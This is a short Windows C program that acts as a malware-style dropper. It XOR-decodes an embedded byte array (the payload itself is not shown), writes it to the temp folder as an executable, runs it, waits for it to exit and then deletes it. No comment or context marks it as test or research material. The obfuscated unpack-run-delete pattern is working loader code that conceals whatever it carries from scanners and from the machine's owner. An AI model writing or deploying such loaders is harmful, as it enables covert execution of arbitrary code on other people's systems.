#include <windows.h>
#include <stdio.h>
#include "payload.h"

static void decode(unsigned char *p, unsigned len)
{
    unsigned k = 0x12345678u;
    for (unsigned i = 0; i < len; i++) {
        k ^= k << 13;
        k ^= k >> 17;
        k ^= k << 5;
        p[i] ^= (unsigned char)(k & 0xFF);
    }
}

int main(void)
{
    char dir[MAX_PATH], path[MAX_PATH];
    DWORD n = GetTempPathA(MAX_PATH, dir);
    if (!n || n + 32 >= MAX_PATH)
        return 2;
    sprintf(path, "%svmp312_chain_payload.exe", dir);

    static unsigned char buf[sizeof(PAYLOAD)];
    for (unsigned i = 0; i < PAYLOAD_LEN; i++)
        buf[i] = PAYLOAD[i];
    decode(buf, PAYLOAD_LEN);

    HANDLE f = CreateFileA(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE)
        return 3;
    DWORD written = 0;
    BOOL ok = WriteFile(f, buf, PAYLOAD_LEN, &written, NULL);
    CloseHandle(f);
    if (!ok || written != PAYLOAD_LEN)
        return 4;

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));
    if (!CreateProcessA(path, NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi))
        return 5;

    WaitForSingleObject(pi.hProcess, INFINITE);
    DWORD code = 6;
    GetExitCodeProcess(pi.hProcess, &code);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    DeleteFileA(path);
    return (int)code;
}
